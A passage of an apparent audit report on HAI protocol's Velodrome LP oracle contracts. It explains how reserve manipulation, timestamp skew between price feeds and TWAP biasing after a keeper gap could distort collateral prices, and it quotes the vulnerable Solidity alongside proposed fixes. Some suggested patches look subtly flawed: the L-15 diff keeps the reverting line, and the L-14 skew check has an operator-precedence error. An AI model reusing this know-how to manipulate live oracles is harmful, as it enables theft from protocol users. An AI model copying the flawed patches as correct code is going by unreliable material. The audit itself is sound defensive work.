When an affected volatile pool enters a reserve state where the smaller normalized reserve is positive but below `ceil(maxReserve / 1e27)`, the oracle returns zero for a nonzero LP value. Operator calls to `updatePrice()` revert, preventing the pessimistic oracle from recording fresh daily lows. After `maxPessimisticPriceAge` elapses, pessimistic reads also revert. Downstream Velo vault relayers and collateral valuation logic that depend on `getCurrentPoolPrice(true)` report invalid prices, disrupting liquidations and other price-gated actions for that collateral type.

### Likelihood Explanation
The flaw is reachable through attacker-controlled pool reserves, but the preconditions are extreme: the smaller reserve must be below `ceil(maxReserve / 1e27)` after normalization, implying a reserve ratio above roughly `1e27` in whole-token terms. Because `updatePrice()` is permissioned, triggering staleness requires sustaining the pathological state or manipulating reserves around honest operator updates for longer than `maxPessimisticPriceAge`.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-459](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L440-L459)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
```
</details>

  - `_updatePrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L467-L505)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }
```
</details>

  - `_getAdjustedPrice()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-550](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L526-L550)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = _getVolatileGeometricMean(reserve0, reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      uint256 totalSupply = poolContract.totalSupply();
      fairReservesPricing = FixedPointMathLib.mulDivDownFullPrecision(2 * p, k, totalSupply) / 1e8;
      fairReservesPricing =
        _capVolatileSingleFeedPrice(fairReservesPricing, totalSupply, reserve0, reserve1, price0, price1);
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:592-603](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L592-L603)

</summary>

```solidity
  function _getVolatileGeometricMean(uint256 _reserve0, uint256 _reserve1) internal pure returns (uint256 _k) {
    if (_reserve0 == 0 || _reserve1 == 0) return 0;

    uint256 maxReserve = _reserve0 > _reserve1 ? _reserve0 : _reserve1;
    uint256 scale = _ceilDiv(maxReserve, VOLATILE_GEOMEAN_SCALE_LIMIT);
    if (scale <= 1) return FixedPointMathLib.sqrt(_reserve0 * _reserve1);

    uint256 scaledReserve0 = _reserve0 / scale;
    uint256 scaledReserve1 = _reserve1 / scale;
    if (scaledReserve0 == 0 || scaledReserve1 == 0) return 0;

    _k = FixedPointMathLib.sqrt(scaledReserve0 * scaledReserve1) * scale;
```
</details>

  - `_getVolatileGeometricMean()`

### Recommendation
Apply the scaled path only when `reserve0 * reserve1` would actually overflow `uint256`, or compute the product and square root using 512-bit precision. If scaling remains necessary, use a method that preserves nonzero reserves. For example, balanced ceil-scaling ensures that no positive reserve is truncated to zero:

```solidity
function _getVolatileGeometricMean(uint256 _reserve0, uint256 _reserve1) internal pure returns (uint256 _k) {
    if (_reserve0 == 0 || _reserve1 == 0) return 0;

    // Only scale if the product would overflow
    unchecked {
        if (_reserve0 <= type(uint256).max / _reserve1) {
            return FixedPointMathLib.sqrt(_reserve0 * _reserve1);
        }
    }

    // Use ceil division to preserve nonzero reserves
    uint256 maxReserve = _reserve0 > _reserve1 ? _reserve0 : _reserve1;
    uint256 scale = _ceilDiv(maxReserve, VOLATILE_GEOMEAN_SCALE_LIMIT);

    uint256 scaledReserve0 = _ceilDiv(_reserve0, scale);
    uint256 scaledReserve1 = _ceilDiv(_reserve1, scale);

    _k = FixedPointMathLib.sqrt(scaledReserve0 * scaledReserve1) * scale;
}
```

Alternatively, consider implementing a full-precision square-root routine that operates on a wider intermediate representation to avoid both overflow and precision loss. This ensures that any pool with positive reserves produces a positive geometric mean.

<a id="l-14-stable-pool-peg-check-ignores-cross-feed-timestamp-skew"></a>

## <span style="color:#3b82f6; font-weight:700;">L-14</span> Stable-pool peg check ignores cross-feed timestamp skew

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=3eb8334f-5304-4c6b-bd17-c0f7ca18934a)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
`PessimisticVeloSingleOracle` prices stable Velodrome pools using two independent Chainlink feeds but validates only per-feed heartbeats. It never checks that the two accepted price rounds were published at similar times, allowing the oracle to combine a stale-but-valid price from one feed with a current price from the other and conclude the pair is still within the configured deviation threshold. This can temporarily overstate LP collateral values during genuine depeg events.

### Description
`PessimisticVeloSingleOracle.sol:348-375` implements `getChainlinkPrice()`, which fetches `latestRoundData()` from a Chainlink feed and enforces `block.timestamp - updatedAt <= heartbeat` for that feed. The function discards the `updatedAt` timestamp and returns only the price.
When both feeds are configured for a stable pool, `getTokenPrices()` in `src/contracts/oracles/PessimisticVeloSingleOracle.sol:403-424` calls `getChainlinkPrice(0)` and `getChainlinkPrice(1)` independently, accepting whichever rounds satisfy their respective heartbeat checks without comparing timestamps. The two price values flow into `_getFairReservesPricing()` at lines 528-541, which calls `_validateStablePriceDeviation(price0, price1)` at lines 573-579. That guard checks whether `higherPrice / lowerPrice <= maxStablePriceDeviation` but has no awareness of when each price was published.

A genuine market depeg can cause one feed to update quickly while the other feed's last round remains within its heartbeat threshold. During that window, `_validateStablePriceDeviation()` compares a stale pre-depeg price against a fresh post-move price and may pass the deviation check even though the underlying pair is no longer near peg. The oracle then applies the stable-pool LP formula using the mismatched pair, overstating collateral value.

The constructor in `src/contracts/oracles/PessimisticVeloSingleOracle.sol:181-220` permits token heartbeats as large as 86400 seconds and does not impose any cross-feed skew bound for dual-feed stable pools.

### Impact Explanation
A dual-feed stable pool can be priced from rounds that are materially separated in time, causing the stable-pool safety check to accept a pair no longer near peg. This temporarily overstates LP and vault collateral values. If an operator calls `updatePrice()` during the skew window, that inflated price can be recorded into `dailyLow`, propagating through the pessimistic pricing path until a lower value is captured or the cache ages out per `maxPessimisticPriceAge`.

### Likelihood Explanation
Exploitation is constrained by Chainlink update cadence and operator behavior. An attacker cannot directly trigger cross-feed skew or call `updatePrice()` without operator authorization. They must wait for natural conditions where both feeds remain heartbeat-valid but diverge in `updatedAt`, then either consume a live price via `getCurrentPoolPrice(false)` or benefit if an authorized keeper happens to update during that window.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:181-220](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L181-L220)

</summary>

```solidity
    // A heartbeat is the amount of time after which we consider a chainlink feed's price to be stale. For major
    // assets like BTC and ETH, this value is 3600 (1 hour). For less actively traded assets, this can be as high as
    // 86400 (1 day). Note that chainlink price feeds update based on price movement of an asset or heartbeat,
    // whichever comes sooner.
    if (_token0Heartbeat < 3600 || _token1Heartbeat < 3600) {
      revert HeartbeatTooShort();
    }

    // set the pool in the constructor, pull token0 and token1 from that
    pool = _pool;
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 _decimals0, uint256 _decimals1,,, bool _stable, address _token0, address _token1) = poolContract.metadata();
    decimals0 = _decimals0;
    decimals1 = _decimals1;
    token0 = _token0;
    token1 = _token1;
    stable = _stable;

    if (poolContract.decimals() != 18) {
      revert NotLpDecimals();
    }

    if (_token0Feed == address(0) && _token1Feed == address(0)) {
      revert NoChainlinkOracle();
    }

    if (_token0Feed != address(0) && IChainlinkOracle(_token0Feed).decimals() != 8) {
      revert NotChainlinkDecimals();
    }

    if (_token1Feed != address(0) && IChainlinkOracle(_token1Feed).decimals() != 8) {
      revert NotChainlinkDecimals();
    }

    // set our feeds and heartbeat
    token0Feed = _token0Feed;
    token1Feed = _token1Feed;
    token0Heartbeat = _token0Heartbeat;
    token1Heartbeat = _token1Heartbeat;
  }
```
</details>

  - Constructor: `token0Heartbeat`, `token1Heartbeat` configuration

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:348-375](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L348-L375)

</summary>

```solidity
  function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
    address feedAddress;
    uint256 heartbeat;
    if (_tokenIndex == 0) {
      feedAddress = token0Feed;
      heartbeat = token0Heartbeat;
    } else {
      feedAddress = token1Feed;
      heartbeat = token1Heartbeat;
    }

    // pull latest data
    (, int256 price,, uint256 updatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();

    // if a price is older than our preset heartbeat, we're in trouble
    if (block.timestamp - updatedAt > heartbeat) {
      revert PriceStale();
    }

    // you mean we can't have negative prices?
    if (price <= 0) {
      revert PriceInvalid();
    }

    _checkSequencerUpAndGracePeriodOver();

    currentPrice = uint256(price);
  }
```
</details>

  - `getChainlinkPrice()`: fetches `updatedAt` but does not return it

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:403-424](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L403-L424)

</summary>

```solidity
  function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
    // check if we have chainlink feeds or TWAP for each token
    if (token0Feed != address(0)) {
      price0 = getChainlinkPrice(0); // returned with 8 decimals
      if (token1Feed != address(0)) {
        price1 = getChainlinkPrice(1); // returned with 8 decimals
      } else {
        // derive token1's price by averaging each sampled token1/token0 price
        price1 = _getTwapDerivedTokenPrice(token0, price0);
        if (price1 == 0) {
          revert InvalidDerivedPrice();
        }
      }
    } else if (token1Feed != address(0)) {
      price1 = getChainlinkPrice(1); // returned with 8 decimals
      // derive token0's price by averaging each sampled token0/token1 price
      price0 = _getTwapDerivedTokenPrice(token1, price1);
      if (price0 == 0) {
        revert InvalidDerivedPrice();
      }
    }
  }
```
</details>

  - `getTokenPrices()`: independently fetches `price0` and `price1` without cross-feed timestamp validation

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:528-541](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L528-L541), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:573-579](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L573-L579)

</summary>

```solidity
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = _normalizeReserve(reserve0, decimals0);
    reserve1 = _normalizeReserve(reserve1, decimals1);

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      _validateStablePriceDeviation(price0, price1);
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);

... [lines 542-572 truncated]

  function _validateStablePriceDeviation(uint256 _price0, uint256 _price1) internal view {
    (uint256 higherPrice, uint256 lowerPrice) = _price0 > _price1 ? (_price0, _price1) : (_price1, _price0);
    uint256 priceDeviation = FixedPointMathLib.mulDivDownFullPrecision(higherPrice, DECIMALS, lowerPrice);

    if (priceDeviation > maxStablePriceDeviation) {
      revert StablePriceDeviation();
    }
```
</details>

  - `_getFairReservesPricing()`: calls `_validateStablePriceDeviation()` for stable pools
  - `_validateStablePriceDeviation()`: compares only numeric ratio without timestamp coherence

<details>
<summary>

[src/interfaces/oracles/IChainlinkOracle.sol:15-18](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/interfaces/oracles/IChainlinkOracle.sol#L15-L18)

</summary>

```solidity
  function latestRoundData()
    external
    view
    returns (uint256 _roundId, int256 _answer, uint256 _startedAt, uint256 _updatedAt, uint256 _answeredInRound);
```
</details>

  - `latestRoundData()`: exposes `updatedAt` but the oracle does not use it for cross-feed alignment

### Recommendation
Modify `getChainlinkPrice()` to return both price and `updatedAt`. In `getTokenPrices()`, when both feeds are configured, capture both timestamps and require that `abs(updatedAt0 - updatedAt1) <= maxDualFeedSkew` before returning the pair. A reasonable starting bound for stable pairs is 300 to 600 seconds, balancing normal feed cadence variation against meaningful depeg windows.

Alternatively, use the older of the two `updatedAt` values as the effective freshness point and enforce a single combined staleness threshold for both feeds. Either approach ensures that `_validateStablePriceDeviation()` evaluates genuinely contemporaneous prices rather than potentially hours-apart observations.

```diff
- function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice) {
+ function getChainlinkPrice(uint256 _tokenIndex) public view returns (uint256 currentPrice, uint256 updatedAt) {
    address feedAddress;
    uint256 heartbeat;
    if (_tokenIndex == 0) {
      feedAddress = token0Feed;
      heartbeat = token0Heartbeat;
    } else {
      feedAddress = token1Feed;
      heartbeat = token1Heartbeat;
    }

-   (, int256 price,, uint256 updatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();
+   (, int256 price,, uint256 roundUpdatedAt,) = IChainlinkOracle(feedAddress).latestRoundData();

-   if (block.timestamp - updatedAt > heartbeat) {
+   if (block.timestamp - roundUpdatedAt > heartbeat) {
      revert PriceStale();
    }

    if (price <= 0) {
      revert PriceInvalid();
    }

    _checkSequencerUpAndGracePeriodOver();

    currentPrice = uint256(price);
+   updatedAt = roundUpdatedAt;
  }
```

Then update `getTokenPrices()` to enforce cross-feed time coherence:

```solidity
function getTokenPrices() public view returns (uint256 price0, uint256 price1) {
  uint256 updatedAt0;
  uint256 updatedAt1;

  if (token0Feed != address(0)) {
    (price0, updatedAt0) = getChainlinkPrice(0);
    if (token1Feed != address(0)) {
      (price1, updatedAt1) = getChainlinkPrice(1);
      // Require temporal coherence for dual-feed stable pools
      if (stable && updatedAt0 > updatedAt1 ? (updatedAt0 - updatedAt1 > maxDualFeedSkew) : (updatedAt1 - updatedAt0 > maxDualFeedSkew)) {
        revert DualFeedSkewExceeded();
      }
    } else {
      price1 = _getTwapDerivedTokenPrice(token0, price0);
      if (price1 == 0) {
        revert InvalidDerivedPrice();
      }
    }
  } else if (token1Feed != address(0)) {
    (price1, updatedAt1) = getChainlinkPrice(1);
    price0 = _getTwapDerivedTokenPrice(token1, price1);
    if (price0 == 0) {
      revert InvalidDerivedPrice();
    }
  }
}
```

Add a constructor parameter for `maxDualFeedSkew` and validate it is reasonable relative to the configured heartbeats. This preserves the intended stable-pool safety property: reject pricing when the two feeds are no longer reporting contemporaneous near-peg observations.

<a id="l-15-oraclejob-reverts-away-delayed-oracle-invalidation-for-velo-vault-collateral"></a>

## <span style="color:#3b82f6; font-weight:700;">L-15</span> OracleJob reverts away delayed-oracle invalidation for Velo vault collateral

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=9f5088b6-a86d-4839-9a51-5c1c3eb2fabf)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When collateral pricing for Velo vault assets flows through `DelayedOracle` backed by `AbstractVeloVaultRelayer`, the rewarded public upkeep path cannot propagate invalidation states from the underlying pessimistic oracle. The atomicity of `OracleJob.workUpdateCollateralPrice()` rolls back the delayed oracle's state transition whenever `updateResult()` returns false, leaving the last valid collateral price active despite the source oracle intentionally signaling invalid data.

### Description
The protocol's incentivized oracle maintenance flows through `RewardedActions.updateCollateralPrice()`, which delegates to `OracleJob.workUpdateCollateralPrice()` at `OracleJob.sol:64-76`. For Velo vault collateral, the integration stack is `DelayedOracle` → `AbstractVeloVaultRelayer` → `PessimisticVeloSingleOracle`.

`PessimisticVeloSingleOracle._getAdjustedPrice()` at `PessimisticVeloSingleOracle.sol:467-505` enforces fail-closed safety conditions: it reverts if the sequencer has recovered without a subsequent price update or if the pessimistic cache data has become stale. Under the new implementation, `AbstractVeloVaultRelayer.getResultWithValidity()` at `AbstractVeloVaultRelayer.sol:62-70` catches those reverts and returns `(0, false)` instead of propagating them.

`DelayedOracle.updateResult()` at `DelayedOracle.sol:58-89` processes that invalid result. When the update delay has elapsed, it writes the invalid feed to `_nextFeed` and transitions `_currentFeed` to the previous `_nextFeed` value, then returns false to signal the invalidity. However, `OracleJob` immediately executes `if (!_delayedOracle.updateResult()) revert OracleJob_InvalidPrice();`, which unwinds the entire transaction and discards the delayed oracle's staged state change to invalid.

By design, the delayed oracle requires two successive invalid updates separated by `updateDelay` to fully transition the current feed from valid to invalid. The bug prevents the rewarded upkeep path from beginning that transition. Repeated keeper calls fail the same way, so the delayed oracle remains on its last valid price. A direct call to `OracleRelayer.updateCollateralPrice()` is insufficient because it only reads the delayed oracle's still-valid current feed. The system remains stuck until an operator bypasses the rewarded path and manually calls `DelayedOracle.updateResult()` outside the OracleJob flow, then waits for the delayed transition to complete.

### Impact Explanation
Collateral accounting and liquidation logic continue using obsolete pricing data during the period when the underlying Velo source has signaled invalid conditions. SAFEs with this collateral type can retain or draw debt against overvalued collateral, and liquidations may not trigger when they should. If market conditions move adversely during the stale-valid window, the protocol accumulates solvency risk that can translate into bad debt. The documented incentivized maintenance path fails exactly when rapid fail-closed behavior is needed.

### Likelihood Explanation
The code path is permissionless and real, but exploitation depends on a realistic invalidation event such as sequencer recovery without a post-recovery update or stale pessimistic cache, which an attacker cannot directly trigger. A permissionless workaround exists: anyone can call `DelayedOracle.updateResult()` directly and later update the collateral price through `OracleRelayer`, so material harm requires that operators and bots rely exclusively on the rewarded path and do not intervene promptly.

### Affected Code
<details>
<summary>

[src/contracts/jobs/OracleJob.sol:64-76](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/jobs/OracleJob.sol#L64-L76)

</summary>

```solidity
  function workUpdateCollateralPrice(bytes32 _cType) external reward {
    if (!shouldWorkUpdateCollateralPrice) revert NotWorkable();

    IDelayedOracle _delayedOracle = IDelayedOracle(address(oracleRelayer.cParams(_cType).oracle));
    (bool _success, bytes memory _returnData) =
      address(_delayedOracle).staticcall(abi.encodeCall(IDelayedOracle.priceSource, ()));
    if (_success && _returnData.length >= 32) {
      address _priceSource = abi.decode(_returnData, (address));
      address(_priceSource).call(abi.encodeCall(IAbstractVeloVaultRelayer.updatePricePerFullShare, ()));
    }
    if (!_delayedOracle.updateResult()) revert OracleJob_InvalidPrice();

    oracleRelayer.updateCollateralPrice(_cType);
```
</details>

  - `workUpdateCollateralPrice(bytes32)`

<details>
<summary>

[src/contracts/oracles/DelayedOracle.sol:58-89](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/DelayedOracle.sol#L58-L89)

</summary>

```solidity
  function updateResult() external returns (bool _success) {
    // Read the price from the median
    (uint256 _priceFeedValue, bool _hasValidValue) = _getPriceSourceResult();

    // Check if the delay to set the new feed passed
    if (!_delayHasElapsed()) {
      // If it hasn't passed, check if the upcoming feed is valid
      // in the case that it is not valid we check if we can fetch a new valid feed to replace it.
      if (!_nextFeed.isValid) {
        // Check if the newly fetched feed is valid
        if (_hasValidValue) {
          // Store the new next Feed
          _nextFeed = Feed(_priceFeedValue, _hasValidValue);
          lastUpdateTime = block.timestamp;
        }

        return _hasValidValue;
      }

      revert DelayedOracle_DelayHasNotElapsed();
    }

    // Update state
    _currentFeed = _nextFeed;
    _nextFeed = Feed(_priceFeedValue, _hasValidValue);
    lastUpdateTime = block.timestamp;

    // Emit event
    emit UpdateResult(_currentFeed.value, lastUpdateTime);

    return _hasValidValue;
  }
```
</details>

  - `updateResult()`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:62-70](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L62-L70)

</summary>

```solidity
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    try veloLpOracle.getCurrentPoolPrice(true) returns (uint256 _veloLpPrice) {
      if (_veloLpPrice == 0) return (0, false);

      _result = _calculatePriceValue(_veloLpPrice);
      _validity = _result > 0;
    } catch {
      return (0, false);
    }
```
</details>

  - `getResultWithValidity()`

<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L467-L505)

</summary>

```solidity
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

    if (adjustedPrice == 0) {
      revert NoValidPriceUpdates();
    }
  }
```
</details>

  - `_getAdjustedPrice(address)`

<details>
<summary>

[src/contracts/proxies/actions/RewardedActions.sol:67-69](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/proxies/actions/RewardedActions.sol#L67-L69)

</summary>

```solidity
  function updateCollateralPrice(address _oracleJob, address _coinJoin, bytes32 _cType) external onlyDelegateCall {
    IOracleJob(_oracleJob).workUpdateCollateralPrice(_cType);
    _exitReward(_oracleJob, _coinJoin);
```
</details>

  - `updateCollateralPrice(address,address,bytes32)`

### Recommendation
Modify `OracleJob.workUpdateCollateralPrice()` to preserve the delayed oracle's state transition when `updateResult()` returns false. Call `updateResult()` without reverting on a false return, then proceed to invoke `oracleRelayer.updateCollateralPrice(_cType)` so the invalid state propagates into SAFE accounting. This allows the delayed oracle to stage and eventually activate an invalid feed over its normal delay schedule. Document and test the multi-step invalidation flow for Velo vault relayer-backed collateral to ensure operators understand that full invalidation requires two successive updates separated by `updateDelay`.

```diff
  if (!_delayedOracle.updateResult()) revert OracleJob_InvalidPrice();
+ _delayedOracle.updateResult();

  oracleRelayer.updateCollateralPrice(_cType);
```

<a id="l-16-single-feed-downside-clamp-is-skipped-on-the-first-update-after-a-missed-day"></a>

## <span style="color:#3b82f6; font-weight:700;">L-16</span> Single-feed downside clamp is skipped on the first update after a missed day

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=79d4cc39-82f6-4d07-9961-87aa78b5d78a)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The 20% daily-drop safeguard for volatile single-feed oracles is not enforced when the first price update following a keeper gap records a new daily low. In default two-day mode, that unbounded low is immediately available to pessimistic price reads and can persist across the lookback window, undervaluing LP collateral beyond intended limits.

### Description
The oracle records a daily low LP price for each UTC day and, for volatile single-feed pools, applies a cap in `_validateSingleFeedDailyLowDecrease()` to prevent the newly recorded low from dropping more than 20% relative to a reference price (`PessimisticVeloSingleOracle.sol:617-633`). The reference is sourced from today's existing low or, if today is empty, from `dailyLow[_day - 1]`. When the immediately preceding day has no valid cached low (zero updates or zero price), `referencePrice` remains zero and the function returns early without enforcing the cap.

After a missed UTC day, `_getAdjustedPrice()` does not require a fully populated multi-day window in the default two-day mode. The function checks whether today has been updated, falls back to yesterday if needed, and then calls `_requirePopulatedPessimisticWindow()`, which is a no-op unless `useThreeDayLow` is enabled (`PessimisticVeloSingleOracle.sol:606-614`). As soon as the keeper records the first update of the new day, that price becomes available to consumers through `getCurrentPoolPrice(true)` even though no prior-day low exists to constrain it.

For single-feed pools, the LP valuation depends on a TWAP-derived price for the unfed token. An attacker who can bias that TWAP around the keeper's first post-gap update can push the recorded daily low far below the 20% step limit. Because the validation logic only checks today's or yesterday's low, the manipulated value is written to `dailyLow[day]` and immediately used by pessimistic reads, bypassing the intended safeguard exactly when keeper liveness is weakest.

### Impact Explanation
A missed keeper day creates a window where the first refresh can cache an artificially low LP price without the intended 20% bound. That low is used by `getCurrentPoolPrice(true)` and propagates into the vault relayer. After the protocol's normal delayed-oracle cycle, the depressed value reaches collateral pricing and can trigger wrongful liquidations or collateral shutdowns that exceed the per-day downside limits designed to protect volatile single-feed deployments.

### Likelihood Explanation
Exploitation depends on a real keeper gap leaving the immediately preceding day empty and on a practical method to depress the derived-token TWAP through the first recovery update. The issue also only affects volatile single-feed deployments operating in two-day mode.

### Affected Code
- `PessimisticVeloSingleOracle.sol:617-633`
  - `_validateSingleFeedDailyLowDecrease()`
- `PessimisticVeloSingleOracle.sol:439-459`
  - `_updatePrice()`
- `PessimisticVeloSingleOracle.sol:467-505`
  - `_getAdjustedPrice()`
- `PessimisticVeloSingleOracle.sol:606-614`
  - `_requirePopulatedPessimisticWindow()`, `_hasValidDailyLow()`

### Recommendation
Modify the validation logic to compare the candidate low against the most recent valid cached low within the supported pessimistic horizon rather than only today's or yesterday's slot. This can be achieved by scanning backward through the relevant daily-low entries until a nonzero value is found:

```solidity
function _validateSingleFeedDailyLowDecrease(uint256 _currentPrice, uint256 _day, uint256 _todaysLow) internal view {
  if (stable || !_isSingleFeed()) return;

  uint256 referencePrice = _todaysLow;
  if (referencePrice == 0 && _day > 0) {
    // scan backward within the pessimistic horizon
    uint256 lookback = useThreeDayLow ? 2 : 1;
    for (uint256 i = 1; i <= lookback && i <= _day; i++) {
      if (_hasValidDailyLow(_day - i)) {
        referencePrice = dailyLow[_day - i];
        break;
      }
    }
  }

